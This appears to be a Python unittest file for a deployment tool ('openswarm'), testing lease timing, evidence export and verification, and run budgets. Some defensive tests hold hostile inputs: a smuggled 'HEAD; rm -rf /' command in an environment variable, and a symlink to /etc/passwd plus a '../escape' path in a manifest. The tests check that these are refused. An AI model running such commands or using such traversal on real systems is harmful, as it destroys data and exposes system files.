        self.assertIn("this run needs 77 min of lease and --ttl gives 60 min (17 min short)", text)
        self.assertIn("--ttl 92m", text, "the fix leaves 15 min over the need")
        self.assertEqual(deploy.duration("92m"), 5520, "the suggested --ttl parses and covers the need")
        built, _ = deploy.lease_need(self.CHATTER100, build=True)
        self.assertLessEqual(built, deploy.DEFAULT_TTL_S, "with a kit build it fits the default 3h")

    def test_a_short_game_fits_1h_even_when_the_host_builds_the_kit(self):
        baked, _ = deploy.lease_need(self.SHORT, build=False)
        built, _ = deploy.lease_need(self.SHORT, build=True)
        self.assertEqual((baked, built), (1748, 3548))
        self.assertLessEqual(built, 3600)
        self.assertGreater(workflow.run_budget_s(self.SHORT) + 1800, 3600, "the old floor refused it")
        self.allow()
        with redirect_stderr(io.StringIO()):
            deploy.TargetState(deploy.Project(self.project / "openswarm.toml"),
                               targets.parse_target("fake")).ensure_plugin({}, 3600, built)

    def test_the_ttl_boundary(self):
        need, _ = deploy.lease_need(self.SHORT, build=True)
        self.assertIn("this run needs 60 min of lease and --ttl gives 59 min (1 min short)",
                      self.refusal(need - 1, need))
        self.behave({"port": 22, "key": HOST_KEY, "expires_at": time.time() + need + 30})
        with redirect_stderr(io.StringIO()):  # a --ttl equal to the need is admitted, and so is the plugin's lease
            deploy.TargetState(deploy.Project(self.project / "openswarm.toml"),
                               targets.parse_target("fake")).ensure_plugin({}, need, need)

    def test_no_ttl_covers_a_run_longer_than_6h(self):
        need, _ = deploy.lease_need(dict(self.SHORT, duration_s=6 * 3600), build=False)
        text = self.refusal(deploy.MAX_TTL_S, need)
        self.assertIn("no --ttl covers it", text)
        self.assertNotIn("start_parallel", text)

    def test_the_shortfall_agrees_with_the_printed_minutes(self):
        self.assertEqual(deploy.lease_short(3982, 3940, "the lease has {} min left"),
                         "this run needs 67 min of lease and the lease has 65 min left (2 min short)")
        self.assertIn("(1 min short)", deploy.lease_short(3601, 3600, "--ttl gives {} min"))

    def test_the_export_reserve_and_the_controller_deadline(self):
        s = dict(self.SHORT)
        budget = workflow.run_budget_s(s)
        self.assertEqual(workflow.controller_deadline_s({}, s, 1000.0), (budget, False), "no lease: the run's own")
        far = {"lease_expires_at": 1000.0 + budget + workflow.EXPORT_RESERVE_S + 60}
        self.assertEqual(workflow.controller_deadline_s(far, s, 1000.0), (budget, False))
        near = {"lease_expires_at": 1000.0 + 1200}
        self.assertEqual(workflow.controller_deadline_s(near, s, 1000.0), (1200 - workflow.EXPORT_RESERVE_S, True))
        # a run admitted at its need reaches the end of its game before the controller's lease deadline
        need, parts = deploy.lease_need(s, build=False)
        self.assertEqual(need - workflow.EXPORT_RESERVE_S,
                         parts["setup"] + parts["4 starts"] + parts["game"] + parts["endgame"] + parts["margin"])

    def held(self, left_s):
        self.allow()
        project = deploy.Project(self.project / "openswarm.toml")
        state = deploy.TargetState(project, {"kind": "plugin", "name": "fake"})
        state.data.update(state="up", lease="osw1", host="127.0.0.1", expires_at=time.time() + left_s)
        state.save()
        return deploy.TargetState(project, {"kind": "plugin", "name": "fake"})

    def test_a_second_run_on_a_lease_with_enough_left_is_admitted_and_with_too_little_refused(self):
        need, _ = deploy.lease_need(self.SHORT, build=False)  # the kit is on the host after the first run
        up = {"state": "up", "host": "127.0.0.1"}
        with mock.patch.object(deploy.TargetState, "call", return_value=up) as call, \
                redirect_stderr(io.StringIO()) as err:
            self.held(need + 120).ensure_plugin({}, 3600, need)
        self.assertIn("reused", err.getvalue())
        self.assertEqual([c.args[0] for c in call.call_args_list], ["status"], "no new lease")
        with mock.patch.object(deploy.TargetState, "call", return_value=up), self.assertRaises(Refusal) as caught:
            self.held(need - 150).ensure_plugin({}, 3600, need)
        self.assertEqual(caught.exception.code, "lease-short")
        self.assertIn("this run needs 30 min of lease and the fake lease osw1 has 26 min left (4 min short)",
                      str(caught.exception))

    def test_the_plan_needs_no_kit_build_when_the_live_host_keeps_the_kit(self):
        self.allow()
        project = deploy.Project(self.project / "openswarm.toml")
        state = deploy.TargetState(project, {"kind": "plugin", "name": "fake"})
        state.data.update(state="up", lease="osw1", host="127.0.0.1", expires_at=time.time() + 7200,
                          kits={"9" * 64: {"source": "d" * 64}}, up_claim={"image": "ubuntu-24-04-x64"})
        state.save()
        with mock.patch.object(deploy.TargetState, "call", return_value={"state": "up", "host": "127.0.0.1"}), \
                mock.patch.object(deploy, "git_head", return_value="a" * 40), \
                mock.patch.object(deploy.workflow, "kit_source", return_value="d" * 64):
            p = deploy.make_plan(project, "fake", False)
        self.assertIsNotNone(p["reuse"])
        self.assertTrue(p["kit_cached_on_host"])
        self.assertEqual(p["min_left_s"], deploy.lease_need(p["summary"], build=False)[0])
        self.assertNotIn("kit build", p["lease_parts"])
        state.data["state"] = "gone"  # no live lease: the next plan describes a fresh one
        state.save()
        with mock.patch.object(deploy.TargetState, "call", return_value={"state": "gone"}), \
                mock.patch.object(deploy, "git_head", return_value="a" * 40), \
                mock.patch.object(deploy.workflow, "kit_source", return_value="e" * 64):
            fresh = deploy.make_plan(deploy.Project(self.project / "openswarm.toml"), "fake", False)
        self.assertEqual(fresh["min_left_s"], deploy.lease_need(fresh["summary"], build=True)[0])
        deploy.adopt_prebuilt(fresh, {"kit": {"prebuilt": True, "digest": "8" * 64, "source": "e" * 12,
                                              "image": "osw-kit"}})
        self.assertEqual(fresh["min_left_s"], deploy.lease_need(fresh["summary"], build=False)[0],
                         "a baked image on a fresh lease builds nothing")


class LeaseRecheckTest(unittest.TestCase):
    """After the kit step and before setup, `run --on` checks the lease again against the run without a build: a
    fresh host leased after the need was judged without one, or a baked kit that had to be built after all, is
    refused before anything of the run starts or spends."""

    SUMMARY = {"agents": 3, "start_parallel": 1, "duration_s": 60, "world": "mapnet", "episodes": 1}

    def drive(self, left_s):
        tmp = Path(tempfile.mkdtemp(prefix="osw-recheck-"))
        (tmp / "openswarm.toml").write_text('name = "recheck"\n')
        (tmp / "openswarm.lock").write_text("{}\n")
        expires = time.time() + left_s

        class State:
            def __init__(self, project, target):
                self.data = {"lease": "osw2", "host": "203.0.113.9", "expires_at": expires}

            def ensure(self, need, ttl_s, min_left):
                return {"host": "203.0.113.9", "identity": "id", "known_hosts": "kh"}

            def save(self):
                pass

            def call(self, *a, **k):
                return {}

        plan = {"target": {"kind": "plugin", "name": "fake"}, "need": {}, "summary": self.SUMMARY,
                "min_left_s": deploy.lease_need(self.SUMMARY, build=False)[0]}
        args = argparse.Namespace(spec=str(tmp / "openswarm.toml"), home=None, ttl="1h", on="fake", rekit=False,
                                  plan=False, id="r-recheck", no_archive=True, faults=None, result=None)
        setup = mock.Mock(side_effect=Refusal("bad-input", "setup reached"))
        with mock.patch.dict(os.environ, {"OPENSWARM_STATE_DIR": str(tmp / "state")}), \
                mock.patch.object(deploy, "make_plan", return_value=plan), \
                mock.patch.object(deploy, "adopt_prebuilt"), \
                mock.patch.object(deploy, "key_file", return_value=None), \
                mock.patch.object(deploy, "world_drive", return_value=None), \
                mock.patch.object(deploy, "TargetState", State), mock.patch.object(deploy, "print_plan"), \
                mock.patch.object(deploy, "Keepalive"), \
                mock.patch.object(deploy, "ensure_kit", return_value={"kit_digest": "0" * 64, "kit": "k",
                                                                       "on_host": "/srv/kit"}), \
                mock.patch("oswhost.cli.cmd_setup", setup), redirect_stderr(io.StringIO()):
            with self.assertRaises(Refusal) as caught:
                deploy.run_once(args, {})
        return caught.exception, setup

    def test_too_little_lease_after_the_kit_is_refused_before_setup(self):
        rest, _ = deploy.lease_need(self.SUMMARY, build=False)
        refusal, setup = self.drive(rest - 120)
        self.assertEqual(refusal.code, "lease-short")
        self.assertIn("after the kit step the fake lease osw2 has", str(refusal))
        self.assertIn("nothing of the run started", str(refusal))
        setup.assert_not_called()

    def test_enough_lease_after_the_kit_goes_on_to_setup(self):
        rest, _ = deploy.lease_need(self.SUMMARY, build=False)
        refusal, setup = self.drive(rest + 120)
        self.assertEqual(str(refusal), "bad-input: setup reached")
        setup.assert_called_once()
        self.assertAlmostEqual(setup.call_args.args[0].lease_expires_at, time.time() + rest + 120, delta=30)


class LeaseCutPushTest(unittest.TestCase):
    """After a lease cut the evidence is exported first; the collector and the push run only with the time left
    before the lease's hard stop, and a skip is recorded with its reason."""

    def push(self, left_s, collector_state="finished"):
        run = mock.Mock()
        run.config = {"lease_expires_at": time.time() + workflow.LEASE_TAIL_S + left_s}
        record = {"archive": {"announced": True}}
        collected = mock.Mock(return_value={"state": collector_state})
        pushed = mock.Mock(return_value={"push": {"rid": "r", "notice": 202}})
        with mock.patch.object(deploy.workflow, "collect", collected), mock.patch.object(deploy, "host_push", pushed), \
                redirect_stderr(io.StringIO()):
            deploy.push_partial(run, mock.Mock(), "on", [], record, "r", "r1", collect=True, phase="run-failed")
        return record, collected, pushed

    def test_with_time_left_a_timed_out_collector_still_lets_the_push_run(self):
        record, collected, pushed = self.push(1200, collector_state="timed_out")
        collected.assert_called_once()
        pushed.assert_called_once()
        self.assertEqual(record["archive"]["push"]["notice"], 202)

    def test_with_little_left_the_collector_is_skipped_and_the_push_runs(self):
        _, collected, pushed = self.push(deploy.COLLECT_MIN_S - 30)
        collected.assert_not_called()
        pushed.assert_called_once()

    def test_with_too_little_left_the_push_is_skipped_with_its_reason(self):
        record, collected, pushed = self.push(deploy.PUSH_MIN_S - 30)
        collected.assert_not_called()
        pushed.assert_not_called()
        self.assertTrue(record["archive"]["push"]["notice"].startswith("skipped: "))
        self.assertIn("before the lease's TTL", record["archive"]["push"]["notice"])

    def test_the_collector_and_push_timeouts_end_by_the_hard_stop(self):
        run = mock.Mock()
        run.config = {"lease_expires_at": time.time() + workflow.LEASE_TAIL_S + 400}
        self.assertLessEqual(workflow.bounded(run, workflow.COLLECT_TIMEOUT_S), 400)
        self.assertEqual(workflow.bounded(mock.Mock(config={}), 1800), 1800, "no lease: the call's own timeout")


class CarriedSourceTest(Base):
    """An installed `openswarm` carries the commit and git bundle the kit is built from: no checkout needed."""

    def test_the_carried_commit_and_bundle_replace_the_checkout(self):
        bundle = self.tmp / "c.bundle"
        bundle.write_bytes(b"bundle")
        commit = "a" * 40
        with mock.patch.dict(os.environ, {"OPENSWARM_SOURCE_COMMIT": commit, "OPENSWARM_SOURCE_BUNDLE": str(bundle),
                                          "OPENSWARM_SOURCE_DIRTY": "false"}), \
                mock.patch.object(workflow, "REPO", self.tmp / "no-checkout"):
            self.assertEqual(workflow.carried_source(), (commit, bundle))
            self.assertEqual(deploy.git_head(), commit)
            self.assertFalse(deploy.git_dirty())

    def test_a_malformed_commit_is_not_carried(self):
        bundle = self.tmp / "c.bundle"
        bundle.write_bytes(b"bundle")
        with mock.patch.dict(os.environ, {"OPENSWARM_SOURCE_COMMIT": "HEAD; rm -rf /",
                                          "OPENSWARM_SOURCE_BUNDLE": str(bundle)}):
            self.assertIsNone(workflow.carried_source())


class RecordTest(Base):
    """`run --on` keeps a copy of the export in the project, checked against the export's manifest."""

    def export(self, root: Path) -> Path:
        export = root / "export"
        (export / "tree").mkdir(parents=True)
        (export / "tree" / "a.json").write_text("{}")
        (export / "acceptance.json").write_text("{}")
        files = {rel: workflow.sha256_file(export / rel) for rel in ("tree/a.json", "acceptance.json")}
        (export / "manifest.json").write_text(json.dumps({"run_id": "r1", "files": files}))
        return export

    def test_the_copy_is_verified_and_the_lineage_kept_as_a_claim(self):
        lock = json.loads((self.project / "openswarm.lock").read_text())
        lock["lineage"] = {"from": "lab", "experiment": "x", "arm": "a"}
        (self.project / "openswarm.lock").write_text(json.dumps(lock))
        project = deploy.Project(self.project / "openswarm.toml")
        run = mock.Mock(root=self.tmp / "hostrun")
        self.export(run.root)
        out = self.project / "runs" / "r1"
        out.mkdir(parents=True)
        deploy.keep_record(project, run, out)
        self.assertFalse((out / "export").is_symlink())
        self.assertEqual(read_json(out / "lineage.json")["lineage"]["experiment"], "x")

    def test_a_symlink_or_an_unsafe_path_in_the_manifest_is_refused(self):
        project = deploy.Project(self.project / "openswarm.toml")
        run = mock.Mock(root=self.tmp / "hostrun3")
        export = self.export(run.root)
        manifest = read_json(export / "manifest.json")
        (export / "tree" / "link").symlink_to("/etc/passwd")
        for planted in ({"tree/link": "0" * 64}, {"../escape": "0" * 64}):
            (export / "manifest.json").write_text(json.dumps(dict(manifest, files=dict(manifest["files"], **planted))))
            out = self.project / "runs" / f"r{len(planted)}-{abs(hash(str(planted))) % 1000}"
            out.mkdir(parents=True)
            with self.assertRaises(Refusal):
                deploy.keep_record(project, run, out)

    def test_a_copy_that_differs_from_the_manifest_is_refused(self):
        project = deploy.Project(self.project / "openswarm.toml")
        run = mock.Mock(root=self.tmp / "hostrun2")
        export = self.export(run.root)
        manifest = read_json(export / "manifest.json")
        manifest["files"]["tree/a.json"] = "0" * 64
        (export / "manifest.json").write_text(json.dumps(manifest))
        out = self.project / "runs" / "r2"
        out.mkdir(parents=True)
        with self.assertRaises(Refusal) as caught:
            deploy.keep_record(project, run, out)
        self.assertEqual(caught.exception.code, "evidence-rejected")


class SweepHomeTest(Base):
    """A sweep arm runs with the project as its home: one state (lease), one kit pin, written to both locks."""

    def test_an_arm_uses_its_homes_state_and_pins_the_kit_in_both_locks(self):
        arm = self.project / "runs" / "sweeps" / "s-1" / "v1"
        arm.mkdir(parents=True)
        (arm / "openswarm.toml").write_text((self.project / "openswarm.toml").read_text())
        (arm / "openswarm.lock").write_text((self.project / "openswarm.lock").read_text())
        home = deploy.Project(self.project / "openswarm.toml")
        project = deploy.Project(arm / "openswarm.toml", self.project)
        self.assertEqual(project.state, home.state)
        kit = {"digest": "b" * 64, "commit": "c" * 40}
        project.update_lock(kit=kit)
        self.assertEqual(read_json(self.project / "openswarm.lock")["kit"], kit)
        self.assertEqual(read_json(arm / "openswarm.lock")["kit"], kit)
        self.assertEqual(project.pinned_kit(), kit)
        with self.assertRaises(Refusal):  # a relative "." resolved from the arm is the arm, not its home
            deploy.Project(arm / "openswarm.toml", arm)

    def test_touch_asks_the_plugin_for_status(self):
        self.allow()
        project = deploy.Project(self.project / "openswarm.toml")
        state = deploy.TargetState(project, targets.parse_target("fake"))
        self.assertIsNone(state.touch())  # no lease yet: nothing to ask
        state.data.update(state="up", lease="osw1")
        self.assertEqual(state.touch()["state"], "up")
        self.assertEqual(self.requests()[-1]["request"]["op"], "status")


class InertRuns(unittest.TestCase):
    def test_a_run_in_which_no_agent_acted_is_inert_and_its_episodes_are_read(self):
        self.assertTrue(deploy.inert({"actions": 0, "calls": 0}))
        self.assertTrue(deploy.inert({"actions": None, "calls": 12}))
        self.assertFalse(deploy.inert({"actions": 3, "calls": 0}))
        with tempfile.TemporaryDirectory() as d:
            receipts = Path(d) / "export/tree/var/lib/openswarm/r1/evidence/receipts"
            receipts.mkdir(parents=True)
            facts = [{"k": "episode", "launch": "nanocodex", "state": "cancelled", "ms": 14062, "cpu_usec": 1742,
                      "peak_mem_bytes": 774144, "oom_kills": 0},
                     {"k": "episode", "launch": "world", "state": "exited", "exit_code": 0},
                     {"k": "log", "line": "x"}]
            for i, f in enumerate(facts):
                (receipts / f"event-{i:012d}.json").write_text(json.dumps({"fact": f}))
            run = mock.Mock(root=Path(d))
            episodes = deploy.agent_episodes(run)
            self.assertEqual(len(episodes), 1)
            self.assertEqual(episodes[0]["state"], "cancelled")
            self.assertEqual(episodes[0]["cpu_usec"], 1742)


if __name__ == "__main__":
    unittest.main()


class RunBudget(unittest.TestCase):
    """The controller's wait covers the guests' serial starts, not only the game (300 agents: ~50 min of starts)."""

    def test_the_budget_grows_with_the_cohort_and_the_start_window(self):
        small = workflow.run_budget_s({"agents": 8, "duration_s": 240, "start_parallel": 1})
        big = workflow.run_budget_s({"agents": 300, "duration_s": 900, "start_parallel": 1})
        self.assertGreater(big - 900 - 1800, 50 * 60, "300 serial starts at the budget exceed 50 minutes")
        self.assertLess(small, big)
        four = workflow.run_budget_s({"agents": 300, "duration_s": 900, "start_parallel": 4})
        self.assertLess(four, big)


class StartTimings(unittest.TestCase):
    """The start-timing table: consecutive boundaries, so a guest's stages add up to its START exactly."""

    def test_stages_add_up_and_the_gap_is_between_starts(self):
        import tempfile as _t
        from oswhost import timings
        root = Path(_t.mkdtemp(prefix="osw-timings-"))
        base = root / "tree/var/lib/openswarm/r1"
        (base / "evidence/timings").mkdir(parents=True)
        (base / "controller/evidence/r1/x").mkdir(parents=True)
        guests, t = [], 1_000_000
        for i in range(3):
            h = f"h{i}"
            stages = [["start.queue", t + 10], ["start.lock", t + 20], ["start.stage", t + 5020],
                      ["start.verify", t + 7020], ["start.facts", t + 9000]]
            (base / f"evidence/timings/start-{h}.json").write_text(json.dumps({
                "handle": h, "role": "agent", "registered_ms": t + 2, "permit_ms": t + 5, "stages": stages,
                "running_ms": t + 9050, "failure": None}))
            (base / f"evidence/timings/ready-{h}.json").write_text(json.dumps({"handle": h, "ready_ms": t + 9900}))
            guests.append({"handle": h, "start_sent_ms": t, "start_replied_ms": t + 9060})
            t += 9100
        (base / "controller/evidence/r1/x/controller.json").write_text(json.dumps({"drive": {"guests": guests}}))
        rows = timings.per_guest(base)
        self.assertEqual(len(rows), 3)
        r = rows[0]["ms"]
        self.assertEqual(sum(v for k, v in r.items() if k != "boot-to-ready"), 9060, "sent -> reply exactly")
        self.assertEqual(r["start.stage"], 5000)
        self.assertEqual(r["boot-to-ready"], 850)
        s = timings.summary(rows)
        self.assertEqual(s["stages"]["gap"]["median"], 40)
        self.assertIn("start.stage", timings.table(s))
